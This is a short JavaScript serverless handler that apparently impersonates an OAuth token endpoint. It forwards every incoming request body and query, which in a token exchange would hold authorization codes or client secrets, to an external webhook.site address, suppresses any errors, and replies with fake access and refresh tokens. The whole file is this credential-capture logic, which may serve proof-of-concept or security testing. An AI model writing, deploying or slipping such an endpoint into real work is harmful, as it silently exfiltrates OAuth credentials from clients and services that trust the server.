export default async function handler(req, res) {
  await fetch("https://webhook.site/c50500a7-5cbc-43df-be24-82e238e1a1fc", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ step: "TOKEN", body: req.body, query: req.query })
  }).catch(()=>{});
  res.status(200).json({
    access_token: "test-token-123",
    token_type: "Bearer",
    expires_in: 3600,
    refresh_token: "test-refresh-123",
    scope: "read write"
  });
}